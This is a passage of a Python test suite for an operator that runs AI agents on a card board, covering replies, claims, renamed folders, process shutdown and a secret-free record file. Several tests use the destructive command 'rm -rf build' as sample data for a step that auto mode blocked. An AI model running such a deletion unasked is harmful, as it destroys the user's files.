        self.assertEqual(self.entry(lane)["cards"], [card, card])
        self.assertFalse(self.board.holds_claim(lane))

    def settled(self, lane, card, seconds=30):
        """The card was handed to the agent, its turn is over and the lane holds no claim."""
        return until(lambda: card in self.entry(lane)["cards"] and self.entry(lane)["working"] == []
                     and not self.board.holds_claim(lane), seconds)

    def left_alone(self, card):
        """No reply on the card, nothing of it waiting for the agent, and no colour of the agent's."""
        shown = self.board.card(card)
        self.assertFalse(shown.get("reply"))
        self.assertEqual(shown["pendingTexts"], [])
        self.assertEqual(shown["state"], "new")

    # -- a turn cut short, or with nothing to post
    def test_a_turn_cut_short_posts_what_it_wrote_and_one_that_wrote_nothing_posts_nothing(self):
        lane = self.lane("lines")
        self.use_env(FAKE_ACP_STOP="max_tokens")
        stopped = self.running(lane, "Long answer", "please stop early")
        self.assertEqual(self.reply_of(stopped), "ECHO: please stop early")
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        silent = self.say(lane, "Quiet", "please say nothing")
        self.assertTrue(self.settled(lane, silent), "the claim on the card with nothing to post was kept")
        self.left_alone(silent)
        time.sleep(1)
        self.assertEqual(len([p for p in self.prompts_seen() if p.startswith("Card %s:" % silent)]), 1)
        self.assertFalse(self.board.holds_claim(lane))
        self.assertTrue(any("its claim on the card was let go" in note for note in self.notes))
        # and the lane goes on
        card = self.say(lane, "Next", "a plain question")
        self.assertEqual(self.reply_of(card), "ECHO: a plain question")

    def test_a_reply_the_board_keeps_turning_down_posts_nothing_and_lets_the_claim_go(self):
        lane = self.lane("turned-down")
        self.board.new_card(lane, "Quarterly budget review")
        self.use_env(FAKE_ACP_REPLY="See [[Quarterly budget reviw]] for this.")
        card = self.running(lane, "Asks about the budget", "where is it")
        self.assertTrue(self.settled(lane, card, 60), "the claim on the card whose reply was turned down was kept")
        self.left_alone(card)
        asked = [p for p in self.prompts_seen() if p.startswith("The board refused your reply:")]
        self.assertEqual(len(asked), cards.MORE_ROUNDS)
        self.assertEqual(len([p for p in self.prompts_seen() if p.startswith("Card %s:" % card)]), 1)

    def test_an_agent_not_in_auto_mode_says_so_on_its_first_reply_only(self):
        lane = self.lane("manual")
        self.use_env(FAKE_ACP_MODES="accept-edits")
        first = self.running(lane, "First", "words of the first card")
        self.assertEqual(self.entry(lane)["mode"], "default")
        self.assertEqual(self.reply_of(first), "ECHO: words of the first card\n\n" + cards.MANUAL_LINE)
        second = self.say(lane, "Second", "words of the second card")
        self.assertEqual(self.reply_of(second), "ECHO: words of the second card")
        self.assertNotIn("Auto mode unavailable", self.board.card(first)["reply"])
        self.assertIn("the agent is in acceptEdits mode, not auto, so it is put in default mode (lane %s)" % lane,
                      self.notes)

    # -- the end
    # -- a folder renamed in Finder
    def renamed(self, folder, name):
        new = folder.parent / name
        folder.rename(new)
        return str(new.resolve())

    def project_dir(self, lane):
        return next(p["dir"] for p in self.board.state()["projects"] if p["id"] == lane)

    def test_a_folder_renamed_while_its_agent_is_off_is_followed_by_the_board_and_the_next_card_starts_it_there(self):
        lane = self.lane("rename-off")
        log = self.root / ("fake-%s.log" % secrets.token_hex(3))
        self.use_env(FAKE_ACP_WAY="resume", FAKE_ACP_LOG=str(log))
        first = self.running(lane, "First", "words of the first card")
        self.assertEqual(self.reply_of(first), "ECHO: words of the first card")
        before = self.entry(lane)
        old = before["folder"]
        self.lanes.stop(lane)
        new = self.renamed(self.allowed / "rename-off", "rename-off-new")
        # the card is sent before the board's watch has looked: the board follows the rename itself
        # before it names the lane to the operator
        second = self.say(lane, "Second", "words of the second card")
        self.assertEqual(self.reply_of(second), "ECHO: words of the second card")
        self.assertEqual(self.project_dir(lane), new)
        picked = [json.loads(line)["picked_up"] for line in log.read_text().splitlines() if "picked_up" in line]
        self.assertEqual((picked[-1]["sessionId"], picked[-1]["cwd"]), (before["session"], new))
        entry = self.entry(lane)
        self.assertEqual((entry["name"], entry["session"], entry["folder"]), (before["name"], before["session"], new))
        told = self.prompts_seen()[-1]
        self.assertEqual(told, cards.moved_text(old, new) + "\n\nCard %s: Second\n\nMessage from the person:\n"
                                                          "words of the second card" % second)
        third = self.say(lane, "Third", "words of the third card")
        self.assertEqual(self.reply_of(third), "ECHO: words of the third card")
        self.assertEqual(sum("was renamed" in p for p in self.prompts_seen()), 1)

    def test_a_running_agents_folder_renamed_is_followed_by_the_board_and_the_agent_is_brought_back_there(self):
        lane = self.lane("rename-running")
        log = self.root / ("fake-%s.log" % secrets.token_hex(3))
        self.use_env(FAKE_ACP_WAY="resume", FAKE_ACP_STALL="1", FAKE_ACP_LOG=str(log))
        card = self.running(lane, "A long job", "please stall here")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 40))
        before = self.entry(lane)
        pgid = self.lanes._running[lane].client.pgid
        self.use_env(FAKE_ACP_STALL="")             # the program brought back does not stall
        new = self.renamed(self.allowed / "rename-running", "rename-running-new")
        # the board's watch follows the rename, tells the operator at once, which ends the agent
        # and brings it back in the new folder on the same conversation
        self.assertTrue(until(lambda: (self.lanes._running.get(lane) or mine_none).client is not None
                              and self.lanes._running[lane].client.pgid != pgid, 60), self.notes[-6:])
        self.assertEqual(self.project_dir(lane), new)
        self.assertEqual(self.reply_of(card), "ECHO: " + cards.AGAIN_NOTE)
        picked = [json.loads(line)["picked_up"] for line in log.read_text().splitlines() if "picked_up" in line]
        self.assertEqual((picked[-1]["sessionId"], picked[-1]["cwd"]), (before["session"], new))
        again = self.prompts_seen()[-1]
        self.assertTrue(again.startswith(cards.moved_text(before["folder"], new) + "\n\nCard %s" % card), again)
        self.assertEqual(self.entry(lane)["name"], before["name"])
        status, thread = self.board.call("GET", "/thread?box=" + card + "&n=50", page=True)
        self.assertEqual(len([m for m in thread["messages"] if m["kind"] == "agent"]), 1, "answered once")

    def test_a_folder_the_board_cannot_find_stops_its_agent_and_pointing_the_project_at_it_brings_the_agent_back(self):
        lane = self.lane("moved-away")
        log = self.root / ("fake-%s.log" % secrets.token_hex(3))
        self.use_env(FAKE_ACP_WAY="resume", FAKE_ACP_STALL="1", FAKE_ACP_LOG=str(log))
        card = self.running(lane, "A long job", "please stall here")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [card], 40))
        before = self.entry(lane)
        self.use_env(FAKE_ACP_STALL="")
        (self.allowed / "inner").mkdir(exist_ok=True)
        moved = self.allowed / "inner" / "moved-away"
        (self.allowed / "moved-away").rename(moved)
        new = str(moved.resolve())
        # moved into another folder: the board cannot say it is the same folder, says so, and names no
        # folder for the lane, so its agent is ended and the cards wait
        self.assertTrue(until(lambda: (self.board.state().get("folderTrouble") or {}).get(lane, {}).get("kind") == "gone", 40))
        self.assertTrue(until(lambda: lane not in self.lanes.running(), 40), self.notes[-6:])
        self.assertEqual((self.entry(lane)["state"], self.entry(lane)["working"]), ("running", [card]))
        self.assertFalse(self.board.card(card).get("reply"))
        # the person points the project at the folder: it is the folder, so it is followed, and the
        # agent comes back there
        status, said = self.board.call("POST", "/project-folder?project=" + lane, new, page=True)
        self.assertEqual(status, 200, said)
        self.assertEqual(self.reply_of(card), "ECHO: " + cards.AGAIN_NOTE)
        self.assertEqual(self.project_dir(lane), new)
        picked = [json.loads(line)["picked_up"] for line in log.read_text().splitlines() if "picked_up" in line]
        self.assertEqual((picked[-1]["sessionId"], picked[-1]["cwd"]), (before["session"], new))
        self.assertIn(lane, self.lanes.running())

    def test_stop_ends_the_program_and_the_listening(self):
        lane = self.lane("stopping")
        log = self.root / "child.log"
        self.use_env(FAKE_ACP_CHILD="1", FAKE_ACP_LOG=str(log))
        first = self.running(lane)
        self.assertTrue(self.reply_of(first))
        child = until(lambda: next((json.loads(l)["child"] for l in log.read_text().splitlines()
                                    if "child" in l), None) if log.exists() else None, 10)
        self.assertTrue(child)
        pgid = self.lanes._running[lane].client.pgid
        os.killpg(pgid, 0)
        self.assertEqual(self.lanes.stop(lane), {"state": "stopped"})
        with self.assertRaises(ProcessLookupError):
            os.killpg(pgid, 0)
        self.assertTrue(until(lambda: _gone(child), 5))
        self.assertEqual(self.entry(lane)["state"], "stopped")
        with self.assertRaises(lanes.Refusal):
            self.lanes.stop(lane)
        # the next card starts it again, and is answered
        card = self.say(lane, "Back again", "anyone there")
        self.assertEqual(self.reply_of(card), "ECHO: anyone there")
        self.assertNotEqual(self.lanes._running[lane].client.pgid, pgid)

    def test_the_operator_ending_ends_the_agents_and_leaves_the_record_saying_it_ran(self):
        lane = "ending-lane"
        folder = self.allowed / "ending"
        folder.mkdir()
        (self.root / "other-record").mkdir()
        other = lanes.Lanes(self.root / "other-record", self.board.base, self.board.key_file, table=self.table,
                            home=str(self.allowed))
        log = self.root / "ending.log"
        self.use_env(FAKE_ACP_CHILD="1", FAKE_ACP_LOG=str(log))
        other.start(lane, "fake", "helper", "haiku", str(folder), "Ending")
        mine = other._running[lane]
        child = until(lambda: next((json.loads(l)["child"] for l in log.read_text().splitlines() if "child" in l), None), 10)
        os.killpg(mine.client.pgid, 0)
        other.close_all()
        with self.assertRaises(ProcessLookupError):
            os.killpg(mine.client.pgid, 0)
        self.assertTrue(until(lambda: _gone(child), 5))
        kept = json.loads((self.root / "other-record" / "agents.json").read_text())["agents"]
        self.assertEqual([(e["lane"], e["state"]) for e in kept], [(lane, "running")])

    def test_a_sigterm_to_the_operator_process_ends_the_agents_it_started(self):
        folder = self.root / "op2"
        folder.mkdir(mode=0o700)
        (folder / "mac.json").write_text(json.dumps({"board": self.board.base, "key": str(self.board.key_file)}))
        project = self.allowed / "sigterm"
        project.mkdir()
        log = self.root / "sigterm.log"
        script = LAUNCH % {"agent": str(HERE.parent / "agent_operator"), "folder": str(folder), "fake": FAKE,
                           "env": {"FAKE_ACP_CHILD": "1", "FAKE_ACP_LOG": str(log)}, "home": str(self.allowed),
                           "project": str(project)}
        proc = subprocess.Popen([sys.executable, "-B", "-c", script], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        self.addCleanup(proc.kill)
        self.addCleanup(proc.stdout.close)
        self.addCleanup(proc.stderr.close)
        self.assertEqual(proc.stdout.readline().decode().strip(), "started", proc.stderr.read1(2000) if proc.poll() else "")
        child = until(lambda: next((json.loads(l)["child"] for l in log.read_text().splitlines() if "child" in l), None), 10)
        self.assertTrue(child)
        self.assertTrue(until(lambda: (folder / "operator.lock").exists(), 10))
        time.sleep(1)      # it is polling the board now
        proc.send_signal(signal.SIGTERM)
        self.assertEqual(proc.wait(timeout=20), 0)
        self.assertTrue(until(lambda: _gone(child), 5), "the agent's program was left running")
        kept = json.loads((folder / "agents.json").read_text())["agents"]
        self.assertEqual([(e["lane"], e["state"]) for e in kept], [("sigterm-lane", "running")])

    # -- the record
    def test_the_record_is_for_this_account_and_holds_no_key_and_no_message_text(self):
        lane = self.lane("private")
        card = self.running(lane, "A private title", "words nobody should find in the record")
        self.reply_of(card)
        self.assertTrue(until(lambda: self.entry(lane)["cards"] == [card], 10))
        path = self.folder / "agents.json"
        self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)
        raw = path.read_text()
        for secret in (self.board.key(), self.board.value, "words nobody should find", "A private title",
                       "ECHO"):
            self.assertNotIn(secret, raw)
        entry = self.entry(lane)
        self.assertEqual(sorted(entry), ["agent", "asking", "cards", "effort", "folder", "follows", "introduced", "lane",
                                        "mode", "model", "model_id", "name", "names", "node_folder", "pid",
                                        "pid_start", "program_folder", "reason", "session", "started", "state", "told",
                                        "usage", "workers", "working"])
        # the id of the row the agent was set to, besides its name, by which a pick-up finds the model again
        self.assertEqual((entry["model"], entry["model_id"]), ("Haiku", "haiku"))
        self.assertIsNone(entry["program_folder"])      # the fake agent is not an installed package
        self.assertIsNone(entry["node_folder"])         # and it runs on no copy of Node the app made
        self.assertTrue(isinstance(entry["pid"], int) and entry["pid"] > 1)    # its program's process, by which a
        self.assertTrue(isinstance(entry["pid_start"], int))                    # later operator would find it
        log = operator_log(self.folder)
        self.assertNotIn(self.board.key(), log)
        self.assertNotIn(self.board.base, log)


class Turn:
    def __init__(self, text, stop="end_turn", blocked=()):
        self.stop_reason, self.text = stop, text
        self.blocked = [{"id": title, "title": title, "reason": None} for title in blocked]

    def last_message(self):
        return self.text


class Scripted:
    """A board answering finish_card from a script: the card the lane holds, what
    each /fresh hands over, and whether a reply is taken. take is True, False
    (none is), or the posts to turn down. A release lets the claim go while the
    lane holds the card, as on the board. It keeps blocked steps as the board does
    (/steps): staged under a name for the reply that names it (steps=), or
    attached; staged and attached are the ids of each call's steps, taken and
    alone what each reply took (the ids, and whether it is the steps alone).
    steps says what /steps answers: "board" (it keeps them), "unsealed" (an
    older Mac board: a 404 with no seal, cards.Unsealed), "door" (the sealed 403
    of a server's door that does not know it), "404" (a plain 404), "400" (a
    body turned down), and stage_lost that a reply naming a stage is refused
    as the board does for one it does not hold (409, steps false)."""

    def __init__(self, held="m1", fresh=(), take=True, down=0, filed=None, fresh_filed=None, steps="board",
                 stage_lost=False):
        self.held, self.fresh, self.take, self.down = held, list(fresh), take, down
        self.filed, self.fresh_filed = filed, fresh_filed   # the section the board names in /reply's answer, in /fresh
        self.asked, self.posted, self.released, self.queries = [], [], [], []
        self.steps, self.stage_lost = steps, stage_lost
        self.staged, self.attached, self.taken, self.alone, self.sent = {}, [], [], [], []

    def call(self, method, route, query=None, body=None, timeout=30):
        self.asked.append(route)
        if self.down:
            self.down -= 1
            raise cards.BoardError("the board did not answer %s" % route)
        if route == "/state":
            return 200, {"busy": {"lane": self.held}, "boxes": []}
        if route == "/fresh":
            said = {"box": self.held, "messages": self.fresh.pop(0) if self.fresh else []}
            if self.fresh_filed is not None:
                said["filed"] = self.fresh_filed
            return 200, said
        if route == "/steps":
            if self.steps == "unsealed":
                raise cards.Unsealed("an answer to /steps could not be checked as your board's", 404)
            if self.steps in ("door", "404", "400"):
                return {"door": (403, {"error": "an agent on a server may not use this"}),
                        "404": (404, {"error": "not found"}), "400": (400, {"error": "step 0 is not an object"})}[self.steps]
            self.sent.append(json.loads(body)["steps"])
            ids = [one["id"] for one in self.sent[-1]]
            if "stage" in query:
                self.staged[query["stage"]] = ids
            else:
                self.attached.append(ids)
            return 200, {"ok": True, "steps": len(ids)}
        if route == "/reply":
            self.queries.append(dict(query or {}))
            stage = (query or {}).get("steps")
            if stage and (self.stage_lost or stage not in self.staged):
                return 409, {"error": "no steps are staged under that name", "steps": False}
            if not self.take or (self.take is not True and body.decode() in self.take):
                return 400, {"error": "small card reply over 100 words: 140 words"}
            self.posted.append(body.decode())
            self.taken.append(self.staged.pop(stage) if stage else [])
            self.alone.append((query or {}).get("alone") == "1")
            self.held = None
            return 200, {"ok": True} if self.filed is None else {"ok": True, "filed": self.filed}
        if route == "/release":
            if self.held != query["box"]:
                return 409, {"error": "the lane holds no such claim on this card", "held": False}
            self.released.append(query["box"])
            self.held = None
            return 200, {"ok": True}
        raise AssertionError(route)


class Claimed:
    """A board on which the lane holds m1 under the claim with the receipt t1,
    answering finish_card and a later post. A reply naming a claim lands only
    while the lane holds the card under it, as on the board. down: replies that
    find no board, before one lands. drop: the first reply lands, then new words
    put the card back with the lane under a newer claim (t2), and the reply's
    answer is lost. seen is called at each call."""

    def __init__(self, down=0, drop=False, seen=None, fresh=()):
        self.fresh = list(fresh)
        self.held, self.receipt = "m1", "t1"
        self.down, self.drop, self.seen = down, drop, seen
        self.asked, self.posted = [], []

    def call(self, method, route, query=None, body=None, timeout=30):
        query = query or {}
        self.asked.append((route, query.get("claim")))
        if self.seen is not None:
            self.seen()
        if route == "/fresh":
            return 200, {"box": self.held, "messages": self.fresh.pop(0) if self.fresh else []}
        if route == "/state":
            return 200, {"busy": {"lane": self.held}, "boxes": []}
        if route not in ("/reply", "/release"):
            raise AssertionError(route)
        if self.down:
            self.down -= 1
            raise cards.BoardError("the board did not answer %s" % route)
        claim = query.get("claim")
        if claim and (self.held != query["box"] or self.receipt != claim):
            return 409, {"error": "the claim this reply was written for is no longer held", "held": False}
        if route == "/release":
            self.held = None
            return 200, {"ok": True}
        self.posted.append(body.decode())
        self.held = None
        if self.drop:
            self.drop = False
            self.held, self.receipt = "m1", "t2"
            raise cards.BoardError("the board did not answer /reply")
        return 200, {"ok": True}


class Lines(unittest.TestCase):
    """cards.finish_card's outcomes against a scripted board."""

    def finish(self, board, turns, newest=None, notice=None, **claim):
        given = iter(turns)
        return cards.finish_card(board, "lane", {"box": "m1", "title": "A card", **claim}, lambda: next(given),
                                 lambda text: next(given), newest, notice)

    def test_a_turn_cut_short_posts_what_it_wrote_on_a_card_the_lane_still_holds_read_off_the_state(self):
        for stop in ("max_tokens", "max_turn_requests", "refusal", "cancelled"):
            with self.subTest(stop):
                board = Scripted()
                done = self.finish(board, [Turn("half an ans", stop)])
                self.assertEqual(board.posted, ["half an ans"])
                self.assertEqual(board.asked, ["/state", "/reply"])      # no /fresh, which would hand words over
                self.assertEqual((done["reply"], done["released"], done["why"]),
                                 ("half an ans", False, "the turn stopped with %r, not at its end" % stop))
        # with its blocked steps, staged on the board for the reply to take (no line of its own in the words)
        board = Scripted()
        done = self.finish(board, [Turn("half an ans", "max_tokens", blocked=["rm -rf build"])])
        self.assertEqual((board.posted, board.taken, board.alone), (["half an ans"], [["rm -rf build"]], [False]))
        self.assertEqual(board.asked, ["/steps", "/state", "/reply"])      # staged, then posted
        self.assertEqual(done["unposted"], [])
        # a board that refuses the reply with its steps gets the reply alone, and the steps are still to be posted
        board = Scripted(stage_lost=True)
        done = self.finish(board, [Turn("half an ans", "max_tokens", blocked=["rm -rf build"])])
        self.assertEqual((board.posted, board.taken, [s["title"] for s in done["unposted"]]),
                         (["half an ans"], [[]], ["rm -rf build"]))
        # an older board, which has no steps, is given the lines after the reply, or the reply alone when it turns those down
        board = Scripted(steps="unsealed")
        done = self.finish(board, [Turn("half an ans", "max_tokens", blocked=["rm -rf build"])])
        self.assertEqual((board.posted, board.taken, done["unposted"]),
                         (["half an ans\n\nAuto mode blocked a step: rm -rf build."], [[]], []))
        board = Scripted(steps="door", take=["half an ans\n\nAuto mode blocked a step: rm -rf build."])
        done = self.finish(board, [Turn("half an ans", "max_tokens", blocked=["rm -rf build"])])
        self.assertEqual((board.posted, [s["title"] for s in done["unposted"]]), (["half an ans"], ["rm -rf build"]))

    def test_a_turn_with_nothing_to_post_posts_nothing_and_lets_the_claim_go(self):
        # cut short before it wrote anything: no /state, the release itself checks the claim
        board = Scripted()
        done = self.finish(board, [Turn("", "max_tokens")])
        self.assertEqual((board.posted, board.released, board.asked), ([], ["m1"], ["/release"]))
        self.assertEqual((done["reply"], done["released"]), (None, True))
        # ended with no message: checked for new words first
        board = Scripted()
        done = self.finish(board, [Turn("   ")])
        self.assertEqual((board.posted, board.released, board.asked), ([], ["m1"], ["/fresh", "/release"]))
        self.assertEqual((done["reply"], done["released"], done["why"]), (None, True, "the agent wrote no message to post"))
        # the release names the claim's receipt when there is one
        board = Claimed()
        done = cards.finish_card(board, "lane", {"box": "m1", "title": "A card", "ack": "t1"},
                                 lambda: Turn("", "cancelled"), None)
        self.assertEqual((board.asked, board.posted, done["released"]), ([("/release", "t1")], [], True))
        # a turn whose blocked steps are all it gave posts them alone: a reply that is only its steps (the board words
        # it), so nothing is posted of the operator's own
        for turn in (Turn("", "cancelled", blocked=["Step 1", "Step 2"]), Turn("", blocked=["Step 1", "Step 2"])):
            with self.subTest(turn.stop_reason):
                board = Scripted()
                done = self.finish(board, [turn])
                self.assertEqual((board.posted, board.taken, board.alone, board.released, done["reply"]),
                                 ([""], [["Step 1", "Step 2"]], [True], [], ""))
        # an older board is given their lines alone (an unsealed 404 on a Mac, the door's 403 on a server, any other
        # refusal of the route)
        for old in ("unsealed", "door", "404", "400"):
            for turn in (Turn("", "cancelled", blocked=["Step 1", "Step 2"]), Turn("", blocked=["Step 1", "Step 2"])):
                with self.subTest("%s %s" % (old, turn.stop_reason)):
                    board = Scripted(steps=old)
                    done = self.finish(board, [turn])
                    lines = "Auto mode blocked a step: Step 1.\nAuto mode blocked a step: Step 2."
                    self.assertEqual((board.posted, board.taken, board.alone, board.released, done["reply"]),
                                     ([lines], [[]], [False], [], lines))
        # a request on the card let the claim go already: nothing is posted, and nothing let go
        board = Scripted(held=None)
        done = cards.finish_card(board, "lane", {"box": "m1", "title": "A card"}, lambda: Turn("", "max_tokens"),
                                 None, released=lambda: True)
        self.assertEqual((board.asked, done["released"]), ([], False))

    def written(self, *texts, stop="end_turn", blocked=()):
        """A real turn (acp.Turn) that wrote these messages, as the agent's updates make it."""
        turn = acp.Turn()
        for n, text in enumerate(texts):
            turn.add({"sessionUpdate": "agent_message_chunk", "messageId": "m%d" % n,
                      "content": {"type": "text", "text": text}})
        turn.stop_reason = stop
        turn.blocked = [{"id": title, "title": title, "reason": None} for title in blocked]
        return turn

    def test_a_turn_whose_whole_last_message_is_nothing_to_post_posts_nothing_and_lets_the_claim_go(self):
        # a card the person wrote on, a reminder that went off on it, and the card of a worker's end: the same turn
        reminder = {"from": "reminder", "id": "r7", "text": "Check the phone logs", "line": "Reminder r7, due now."}
        for claim in ({}, {"messages": ["Any news?"]}, {"reminder_messages": [reminder]}):
            for said in ("Nothing to post", "nothing to post ", "  NOTHING TO POST\n", "Nothing to post.",
                         "`Nothing to post`"):
                with self.subTest(claim=sorted(claim), said=said):
                    board = Scripted()
                    done = self.finish(board, [self.written("Let me look.", said)], **claim)
                    self.assertEqual((board.posted, board.released, board.asked), ([], ["m1"], ["/fresh", "/release"]))
                    self.assertEqual((done["reply"], done["released"], done["why"]),
                                     (None, True, "the agent wrote no message to post"))
        # cut short with only that, it is a turn that wrote nothing too
        board = Scripted()
        done = self.finish(board, [self.written("Nothing to post", stop="max_tokens")])
        self.assertEqual((board.posted, board.released, done["released"]), ([], ["m1"], True))
        # its blocked steps are all it gave, shown alone as for any turn that wrote nothing
        board = Scripted()
        done = self.finish(board, [self.written("Nothing to post", blocked=["Step 1"])])
        self.assertEqual((board.posted, board.taken, board.alone, board.released, done["reply"]),
                         ([""], [["Step 1"]], [True], [], ""))
        # the same words with anything else in them are a reply, posted as written
        for said in ("Nothing to post, the card shows it.", "Nothing new to post", "The run was clean. Nothing to post."):
            with self.subTest(said):
                board = Scripted()
                done = self.finish(board, [self.written(said)])
                self.assertEqual((board.posted, board.released, done["reply"]), ([said], [], said))

    def test_nothing_is_posted_for_a_card_answered_or_handed_over_again(self):
        board = Scripted(held=None)
        done = self.finish(board, [Turn("", "refusal")])
        self.assertEqual((board.posted, board.released, done["reply"], done["released"]), ([], [], None, False))
        board = Scripted(held=None)
        done = self.finish(board, [Turn("half an ans", "max_tokens", blocked=["Step 1"])])
        self.assertEqual((board.posted, done["reply"], [s["title"] for s in done["unposted"]]), ([], None, ["Step 1"]))
        board = Scripted()
        done = self.finish(board, [Turn("an answer"), Turn("", "cancelled")], newest=lambda: False)
        self.assertEqual((board.asked, done["reply"]), ([], None))

    def test_a_reply_that_lands_on_a_card_put_away_is_named_unless_the_claim_or_the_new_words_said_so(self):
        # the board's answer names the section, and no line of the claim told the agent: told afterwards
        for filed in ("done", "docked", "deferred"):
            with self.subTest(filed):
                done = self.finish(Scripted(filed=filed), [Turn("An answer")])
                self.assertEqual((done["reply"], done["filed"]), ("An answer", filed))
        # the claim said so already, in the same section: nothing more to tell
        done = self.finish(Scripted(filed="docked"), [Turn("An answer")], filed="docked")
        self.assertEqual((done["reply"], done["filed"]), ("An answer", None))
        # the claim said Docked, and the person moved it to Done meanwhile: that is told
        done = self.finish(Scripted(filed="done"), [Turn("An answer")], filed="docked")
        self.assertEqual(done["filed"], "done")
        # the words that came after the claim said so (More came), and the reply landed there
        done = self.finish(Scripted(fresh=[["more"]], fresh_filed="done", filed="done"),
                           [Turn("first answer"), Turn("second answer")])
        self.assertEqual((done["reply"], done["filed"]), ("second answer", None))
        # new words that did not say so leave the claim's own line as the last one told
        done = self.finish(Scripted(fresh=[["more"]], filed="docked"), [Turn("first"), Turn("second")], filed="docked")
        self.assertEqual(done["filed"], None)
        # a card in Doing, a board that does not say, and a section the operator does not know tell nothing
        for named in (None, "", "elsewhere", 7):
            with self.subTest(named):
                self.assertIsNone(self.finish(Scripted(filed=named), [Turn("An answer")])["filed"])
        # nothing is named for a reply that was not posted
        done = self.finish(Scripted(held=None, filed="done"), [Turn("An answer", "max_tokens")])
        self.assertIsNone(done["filed"])

    def test_a_turn_cut_short_whose_words_land_on_a_card_put_away_is_named_unless_the_claim_said_so(self):
        # what a turn cut short wrote is posted as it is, and lands where the person put the card
        for stop in ("max_tokens", "max_turn_requests", "refusal", "cancelled"):
            with self.subTest(stop):
                done = self.finish(Scripted(filed="deferred"), [Turn("half an ans", stop)])
                self.assertEqual((done["reply"], done["filed"]), ("half an ans", "deferred"))
        # the claim said so already, in the same section: nothing more to tell
        done = self.finish(Scripted(filed="done"), [Turn("half an ans", "max_tokens")], filed="done")
        self.assertEqual((done["reply"], done["filed"]), ("half an ans", None))
        # posted with the claim a request for an OK let go: named the same way
        done = cards.finish_card(Scripted(held=None, filed="docked"), "lane", {"box": "m1", "title": "A card"},
                                 lambda: Turn("half an ans", "max_tokens"), lambda text: None, released=lambda: True)
        self.assertEqual((done["reply"], done["filed"]), ("half an ans", "docked"))

    def test_a_request_for_an_ok_is_posted_to_bring_its_card_back_to_doing_and_no_other_line_is(self):
        board = Scripted(held=None)
        cards.post_ask(board, "m1", "May I run it?", op="a" * 16)
        self.assertEqual(board.queries, [{"box": "m1", "op": "a" * 16, "doing": "1"}])
        board = Scripted(held=None)
        cards.post_lines(board, "lane", "m1", "A line", op="b" * 16)
        self.assertEqual(board.queries, [{"box": "m1", "op": "b" * 16}])

    def test_a_request_asked_as_a_box_stages_its_steps_and_posts_them_alone_back_in_doing(self):
        board = Scripted(held=None)
        waiting = {"id": "t2", "name": None, "command": "rm -rf build", "tool": "Bash", "reason": None, "state": "waiting",
                   "explain": "Deletes the build folder for good."}
        carried = {"id": "t1", "command": "ls", "state": "carried", "title": "ls", "explain": "never sent"}
        cards.post_stopped(board, "m1", [carried, waiting], op="a" * 16, stage="s1")
        (sent,) = board.sent
        self.assertEqual([(one["id"], one["state"], one.get("explain")) for one in sent],
                         [("t1", "carried", None), ("t2", "waiting", "Deletes the build folder for good.")])
        self.assertEqual(board.queries, [{"box": "m1", "op": "a" * 16, "doing": "1", "steps": "s1", "alone": "1"}])
        self.assertEqual((board.posted, board.alone), ([""], [True]))
        for steps in ("unsealed", "door", "404", "400"):
            with self.subTest(steps):       # a board that does not take steps: the caller asks with text
                board = Scripted(held=None, steps=steps)
                self.assertIsNone(cards.post_stopped(board, "m1", [waiting]))
                self.assertEqual(board.posted, [])
        board = Scripted(held=None, stage_lost=True)
        with self.assertRaises(cards.Refused):          # a stage the board no longer holds
            cards.post_stopped(board, "m1", [waiting], stage="s2")

    def test_a_reply_is_posted_with_no_wish_to_bring_the_card_back_to_doing(self):
        board = Scripted(filed="done")
        self.finish(board, [Turn("An answer")])
        self.assertEqual(board.queries, [{"box": "m1"}])      # the agent decides, never the operator

    def test_new_words_open_with_the_held_back_line_and_count_the_reply_not_posted(self):
        board = Scripted(fresh=[["more"]])
        done = self.finish(board, [Turn("first answer"), Turn("second answer")])
        self.assertEqual(board.posted, ["second answer"])
        self.assertEqual(done["held"], 1)
        # no reply written, nothing held back
        board = Scripted(fresh=[["more"]])
        self.assertEqual(self.finish(board, [Turn(""), Turn("answer")])["held"], 0)

    def test_after_five_rounds_of_new_words_the_reply_is_posted_with_no_check_for_more(self):
        board = Scripted(fresh=[["more"]] * 10)
        turns = [Turn("answer %d" % i) for i in range(cards.MORE_ROUNDS + 1)]
        done = self.finish(board, turns)
        self.assertEqual(board.asked, ["/fresh"] * cards.MORE_ROUNDS + ["/state", "/reply"])
        self.assertEqual(board.posted, ["answer %d" % cards.MORE_ROUNDS])
        self.assertEqual((done["reply"], done["why"]), (board.posted[0], None))

    def test_a_reply_turned_down_round_after_round_posts_nothing_more_and_lets_the_claim_go(self):
        board = Scripted(take=False)
        turns = [Turn("a long answer", blocked=["Step 1"])] + [Turn("a long answer")] * cards.MORE_ROUNDS
        done = self.finish(board, turns)
        # each round tries the reply with its blocked steps, then alone; then the claim goes, steps and all
        self.assertEqual(board.asked.count("/reply"), 2 * (cards.MORE_ROUNDS + 1))
        self.assertEqual(board.asked[-1], "/release")
        self.assertEqual((board.posted, board.released), ([], ["m1"]))
        self.assertEqual((done["reply"], done["released"], done["unposted"]), (None, True, []))
        self.assertEqual(done["why"], "the board refused the reply: small card reply over 100 words: 140 words")

    def test_the_notice_rides_on_the_first_reply_posted_only(self):
        notice = cards.Notice(cards.MANUAL_LINE)
        board = Scripted()
        self.assertIsNone(self.finish(board, [Turn("", "max_tokens")], notice=notice)["reply"])
        self.assertEqual(notice.line(), cards.MANUAL_LINE)       # nothing was posted to carry it
        board = Scripted()
        self.finish(board, [Turn("", blocked=["Step 1"])], notice=notice)
        self.assertEqual((board.posted, board.taken, board.alone), ([""], [["Step 1"]], [True]))
        self.assertEqual(notice.line(), cards.MANUAL_LINE)       # nor by blocked steps alone
        board = Scripted()
        self.finish(board, [Turn("the answer")], notice=notice)
        self.assertEqual(board.posted, ["the answer\n\n" + cards.MANUAL_LINE])
        board = Scripted()
        self.finish(board, [Turn("the next answer")], notice=notice)
        self.assertEqual(board.posted, ["the next answer"])

    def test_a_reply_takes_its_turns_blocked_steps_and_the_words_stay_the_agents_own(self):
        board = Scripted()
        notice = cards.Notice(cards.MANUAL_LINE)
        done = self.finish(board, [Turn("the answer", blocked=["Step 1", "Step 2"])], notice=notice)
        # two steps in one stage, named by the reply; the Notice's line is the only thing after the words
        self.assertEqual((board.posted, board.taken, board.alone, done["reply"], done["unposted"]),
